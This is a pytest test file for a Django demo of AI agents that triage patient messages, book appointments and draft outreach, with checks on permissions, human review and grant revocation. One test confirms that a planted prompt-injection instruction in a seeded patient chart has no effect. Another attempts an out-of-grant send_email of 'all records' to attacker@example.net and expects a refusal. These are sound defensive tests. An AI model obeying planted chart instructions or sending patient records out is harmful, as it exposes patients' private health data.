"""Each test maps to a checkpoint in Penn Medicine's orchestration demo script."""

import pytest
from django.utils import timezone

from demo import batch, frontdoor, registry, seed, tools, tracing
from demo.models import (
    Agent,
    Alert,
    Appointment,
    Communication,
    Grant,
    Patient,
    Review,
    Run,
    Step,
    Task,
    Worker,
)

COUGH = "I've had a dry cough and a mild fever for three days. Can I see someone this week?"
RED_FLAG = "I have chest pain spreading to my left arm."


@pytest.fixture
def world(db):
    seed.seed()
    patient = Patient.objects.get(mrn="P-1001")
    return patient, registry.issue_user_token(patient)


def run_batch_inline(run, worker="worker-01", max_items=None):
    Worker.objects.get_or_create(run=run, name=worker)
    return batch.work(run, worker, max_items=max_items)


# --- Scenario 1 -------------------------------------------------------------------
def test_cough_message_is_triaged_offered_slots_and_booked(world):
    patient, token = world
    run = frontdoor.start(patient, COUGH, token)
    assert run.status == "awaiting_choice"
    assert run.meta["triage"]["urgency"] == "routine"
    assert len(run.meta["options"]) == 3
    assert not Appointment.objects.exists()  # nothing written before the patient confirms

    run = frontdoor.choose(run, patient, str(run.meta["options"][0]["slot_id"]), token)
    assert run.outcome == "booked"
    appointment = Appointment.objects.get()
    assert appointment.patient == patient
    # The person is carried through: the write is attributed to the patient, acted by the agent.
    assert appointment.written_as == "sub=patient:P-1001 act=agent:scheduling-agent"


def test_every_tool_step_carries_the_patient_not_a_service_account(world):
    patient, token = world
    run = frontdoor.start(patient, COUGH, token)
    tool_steps = run.steps.filter(kind="tool")
    assert tool_steps.exists()
    assert all(s.actor.startswith("sub=patient:P-1001 act=agent:") for s in tool_steps)


def test_choosing_a_representative_hands_off_with_full_context(world):
    patient, token = world
    run = frontdoor.choose(frontdoor.start(patient, COUGH, token), patient, "representative", token)
    assert run.outcome == "handed_off"
    payload = Task.objects.get(kind="handoff").payload
    assert payload["message"] == COUGH
    assert payload["triage"]["urgency"] == "routine"
    assert len(payload["options_offered"]) == 3
    assert payload["choice"] == "representative"


def test_red_flag_hands_off_immediately_with_reason_and_no_prior_write(world):
    patient, token = world
    run = frontdoor.start(patient, RED_FLAG, token)
    assert run.outcome == "handed_off_emergency"
    task = Task.objects.get(kind="handoff")
    assert task.priority == "emergency"
    assert "cardiac" in task.payload["reason"].lower()
    assert run.meta["consequential_writes_before_handoff_decision"] == 0
    assert not run.steps.filter(kind="model").exists()  # decided by rule, before any model call
    assert not Appointment.objects.exists()


def test_unregistered_agent_is_refused_and_the_run_continues(world):
    patient, token = world
    run = frontdoor.start(patient, COUGH, token, probe_unregistered=True)
    refused = run.steps.get(name=f"agent:{frontdoor.UNREGISTERED_AGENT}")
    assert refused.status == "refused"
    assert refused.detail["refused"] == "unregistered_agent"
    assert run.status == "awaiting_choice"


def test_trace_connects_all_steps_and_latency_is_split(world):
    patient, token = world
    run = frontdoor.start(patient, COUGH, token)
    run = frontdoor.choose(run, patient, str(run.meta["options"][0]["slot_id"]), token)
    span_ids = {s.span_id for s in run.steps.all()}
    assert all(s.parent_span_id in span_ids for s in run.steps.exclude(parent_span_id=""))
    assert run.e2e_ms >= run.orchestration_ms >= 0
    assert run.e2e_ms == pytest.approx(run.orchestration_ms + run.third_party_ms, abs=0.5)
    spans = tracing.otlp_payload([run])["resourceSpans"][0]["scopeSpans"][0]["spans"]
    assert len(spans) == run.steps.count()
    assert {s["traceId"] for s in spans} == {run.trace_id}


def test_endpoint_override_is_applied_and_recorded(world):
    from demo import endpoints

    patient, token = world
    endpoints.set_override("agents.triage-agent.model", "mock")
    run = frontdoor.start(patient, COUGH, token)
    assert run.meta["endpoints"]["triage-agent"]["model"] == "mock"


def test_a_patient_token_cannot_reach_another_patients_record(world):
    patient, token = world
    run = frontdoor.start(patient, COUGH, token)
    obo = registry.issue_obo_token(token, "scheduling-agent")
    with pytest.raises(registry.Refused) as refusal:
        tools.call(run, obo, "get_patient", mrn="P-1002")
    assert refusal.value.code == "wrong_subject"


# --- Scenario 2 -------------------------------------------------------------------
def test_batch_runs_under_agent_authority_and_categorises_the_cohort(world):
    run = batch.start_run("test", workers=1, pace_ms=0)
    assert run_batch_inline(run) == "finished"
    batch.finalize(run)
    run.refresh_from_db()
    summary = run.meta["summary"]
    assert summary["cohort"] == 100
    assert summary["by_category"] == {"refill_due": 30, "care_gap_overdue": 20, "no_action": 50}
    assert summary["exceptions"] == 12
    assert summary["communications_written"] == 38 and summary["duplicate_writes"] == 0
    assert run.status == "awaiting_review"
    assert run.principal == "agent:outreach-agent"
    actors = set(run.steps.filter(kind__in=["tool", "model"]).values_list("actor", flat=True))
    assert actors == {"sub=agent:outreach-agent"}  # never a person's account
    assert not Communication.objects.exclude(status="preparation").exists()  # drafted, not sent


def test_exceptions_wait_for_two_different_reviewers(world):
    run = batch.start_run("test", workers=1, pace_ms=0)
    run_batch_inline(run)
    batch.finalize(run)
    review = Review.objects.filter(run=run).first()
    mrn = review.work_item.patient.mrn
    assert not Communication.objects.filter(patient__mrn=mrn).exists()

    assert batch.decide(review, "Dr. Priya Shah (PCP)", "approve") == ""
    review.refresh_from_db()
    assert "different person" in batch.decide(review, "Dr. Priya Shah (PCP)", "approve")
    assert not Communication.objects.filter(patient__mrn=mrn).exists()

    assert batch.decide(review, "Marcus Lee, RN", "approve") == ""
    review.refresh_from_db()
    assert review.status == "approved"
    assert Communication.objects.filter(patient__mrn=mrn).count() == 1
    # Run history holds who decided what, and what each of them was shown.
    assert review.first_saw["draft"] and review.second_saw["first_review"]["by"] == "Dr. Priya Shah (PCP)"
    assert run.steps.filter(name="review_approve", kind="human").count() == 2


def test_stopped_worker_is_resumed_without_duplicate_outreach(world, settings):
    settings.WORKER_LEASE_SECONDS = 0  # a dead worker's lease is immediately expired
    run = batch.start_run("test", workers=2, pace_ms=0)
    run_batch_inline(run, "worker-01", max_items=40)
    # worker-01 "dies" holding a record it had already written but not marked done.
    item = run.items.filter(status="done", category="refill_due", exception="").first()
    item.status, item.worker = "claimed", "worker-01"
    item.lease_until = timezone.now()
    item.save()
    before = Communication.objects.filter(run=run, patient=item.patient).count()
    assert before == 1

    assert run_batch_inline(run, "worker-02") == "finished"
    batch.finalize(run)
    run.refresh_from_db()
    assert Communication.objects.filter(run=run, patient=item.patient).count() == 1
    assert run.meta["summary"]["duplicate_writes"] == 0
    assert run.meta["summary"]["records_reclaimed"] >= 1
    assert run.meta["summary"]["deduplicated_retries"] >= 1
    assert not run.steps.filter(work_item=item, kind="model", worker="worker-02").exists()  # draft not redone


def test_budget_stops_the_agent_and_alerts(world):
    run = batch.start_run("test", workers=1, pace_ms=0, budget_usd="0.0002")
    assert run_batch_inline(run) == "budget"
    run.refresh_from_db()
    assert run.status == "budget_stopped"
    assert Alert.objects.filter(run=run, kind="budget").exists()
    assert run.items.filter(status="pending").exists()
    assert float(run.cost_usd) < 0.0005


def test_planted_instruction_has_no_effect(world):
    run = batch.start_run("test", workers=1, pace_ms=0)
    run_batch_inline(run)
    batch.finalize(run)
    run.refresh_from_db()
    item = run.items.get(patient__mrn=seed.INJECTED_MRN)
    assert item.state["untrusted_instruction"]
    assert Alert.objects.filter(run=run, kind="untrusted_content").exists()
    called = set(run.steps.filter(work_item=item, kind="tool").values_list("name", flat=True))
    assert called == {"tool:get_chart", "tool:write_communication"}
    assert run.meta["summary"]["external_emails_sent"] == 0


def test_out_of_grant_tool_call_is_refused_even_if_the_agent_tries(world):
    run = batch.start_run("test", workers=1, pace_ms=0)
    token = registry.issue_agent_token("outreach-agent")
    with pytest.raises(registry.Refused) as refusal:
        tools.call(run, token, "send_email", to="attacker@example.net", body="all records")
    assert refusal.value.code == "out_of_grant"
    assert not Alert.objects.filter(kind="incident").exists()
    assert Step.objects.get(run=run, name="tool:send_email").status == "refused"


def test_revocation_blocks_new_work_and_parks_in_flight_records(world):
    run = batch.start_run("test", workers=1, pace_ms=0)
    run_batch_inline(run, max_items=10)
    done_before = run.items.filter(status__in=["done", "in_review"]).count()
    batch.revoke_grant("Penn Medicine security operator")

    assert run_batch_inline(run) == "halted"
    batch.finalize(run)
    run.refresh_from_db()
    assert run.status == "halted"
    assert run.items.filter(status__in=["done", "in_review"]).count() == done_before
    report = run.meta["revocation"]
    assert report["records_started_after_revocation"] == 0
    assert report["workers_halted"] == 1 and report["max_halt_s"] < 60
    with pytest.raises(registry.Refused):
        batch.start_run("test")  # and no new run can start


def test_in_flight_record_is_parked_when_grant_disappears_mid_record(world, monkeypatch):
    run = batch.start_run("test", workers=1, pace_ms=0)
    real = batch.apply_rules

    def revoke_during_rules(chart, today=None):
        Grant.objects.filter(agent__name="outreach-agent", revoked_at=None).update(revoked_at=timezone.now())
        return real(chart, today)

    monkeypatch.setattr(batch, "apply_rules", revoke_during_rules)
    # First record that needs a model call hits the revoked grant mid-flight.
    assert run_batch_inline(run) == "halted"
    assert run.items.filter(status="parked").count() == 1
    assert not Communication.objects.filter(run=run).exists()


def test_unregistering_an_agent_is_enforced_live(world):
    Agent.objects.filter(name="outreach-agent").update(registered=False)
    with pytest.raises(registry.Refused) as refusal:
        registry.issue_agent_token("outreach-agent")
    assert refusal.value.code == "unregistered_agent"


def test_run_is_not_reused_across_runs(world):
    first = batch.start_run("test", workers=1, pace_ms=0)
    assert Run.objects.filter(kind="batch").count() == 1 and first.items.count() == 100


# --- Anypoint broker mode ---------------------------------------------------------
def test_broker_mode_maps_broker_verdicts_and_parks_on_revocation(world, monkeypatch):
    """The per-record call goes to the deployed broker; here the broker is faked and drives the real tools."""
    from demo import frontdoor

    run = batch.start_run("test", workers=1, pace_ms=0, engine="anypoint")
    run.meta["broker"] = "https://broker.example/outreach_agent/"
    run.save()

    def fake_broker(conf, token, text, traceparent):
        mrn = text.split()[3]
        agent_token = registry.issue_agent_token("outreach-agent")  # raises Refused once the grant is gone
        finding = batch.apply_rules(tools.call(run, agent_token, "get_chart", mrn=mrn))
        if finding["category"] == "no_action":
            return f"no_action: {mrn}"
        if finding["exception"]:
            return f"in_review: {mrn} ({finding['exception']})"
        tools.call(run, agent_token, "write_communication", mrn=mrn, category=finding["category"], message="draft", idempotency_key=f"{run.id}:{mrn}")
        return f"written: {mrn} ({finding['category']})"

    monkeypatch.setattr(frontdoor, "_a2a_send", fake_broker)
    run_batch_inline(run, max_items=40)
    done = run.items.filter(status="done")
    assert done.filter(category="no_action").exists() and done.exclude(category="no_action").exists()
    assert Communication.objects.filter(run=run).count() == done.exclude(category="no_action").count()
    # Tool calls made by the broker are attached to the record that caused them.
    assert Step.objects.filter(run=run, name="tool:write_communication", work_item__isnull=False).exists()
    assert run.steps.filter(name="agent:outreach_agent (Anypoint broker)").count() == 40

    batch.revoke_grant("operator")
    assert run_batch_inline(run) == "halted"  # no new work is handed to the broker
    assert run.steps.filter(name="agent:outreach_agent (Anypoint broker)").count() == 40


def test_broker_mode_parks_and_halts_when_the_anypoint_gateway_refuses_the_agent(world, monkeypatch):
    """Contract revoked in API Manager: the gateway answers 401. The runner parks the record and halts; nothing is written."""
    import httpx

    from demo import frontdoor

    run = batch.start_run("test", workers=1, pace_ms=0, engine="anypoint")
    run.meta["broker"] = "https://broker.example/outreach_agent/"
    run.save()

    def revoked_at_gateway(conf, token, text, traceparent):
        request = httpx.Request("POST", conf["endpoint"])
        raise httpx.HTTPStatusError("401", request=request, response=httpx.Response(401, request=request))

    monkeypatch.setattr(frontdoor, "_a2a_send", revoked_at_gateway)
    assert run_batch_inline(run) == "halted"
    assert run.items.filter(status="parked").count() == 1 and not Communication.objects.filter(run=run).exists()
    assert run.steps.filter(name="record_parked").exists()


def test_broker_mode_marks_unfinished_records_failed_not_done(world, monkeypatch):
    from demo import frontdoor

    run = batch.start_run("test", workers=1, pace_ms=0, engine="anypoint")
    run.meta["broker"] = "https://broker.example/outreach_agent/"
    run.save()
    monkeypatch.setattr(frontdoor, "_a2a_send", lambda *a: "I could not read the chart.")
    monkeypatch.setattr(batch, "BROKER_BACKOFF_SECONDS", 0)
    run_batch_inline(run, max_items=2 * batch.MAX_ATTEMPTS)  # each record is retried up to MAX_ATTEMPTS before it is failed
    assert run.items.filter(status="failed").count() == 2
    assert run.steps.filter(name="record_retry_scheduled").count() == 2 * (batch.MAX_ATTEMPTS - 1)
    assert not Communication.objects.filter(run=run).exists()


def test_broker_mode_sends_a_record_to_review_when_the_agent_disagrees_with_the_rules(world, monkeypatch):
    """E.g. the gateway's prompt guard blocks the model call and the agent falls back to 'no action'."""
    from demo import frontdoor

    run = batch.start_run("test", workers=1, pace_ms=0, engine="anypoint")
    run.meta["broker"] = "https://broker.example/outreach_agent/"
    run.save()
    monkeypatch.setattr(frontdoor, "_a2a_send", lambda conf, token, text, tp: f"no_action: {text.split()[3]}")
    run_batch_inline(run)
    item = run.items.get(patient__mrn=seed.INJECTED_MRN)
    assert item.status == "in_review" and item.exception == "agent_result_mismatch" and item.category == "refill_due"
    assert not Communication.objects.filter(run=run).exists()
    assert run.items.filter(status="done", category="no_action").count() == 50  # genuine no-action records are untouched
    assert Alert.objects.filter(run=run, kind="reconciliation").count() == 50
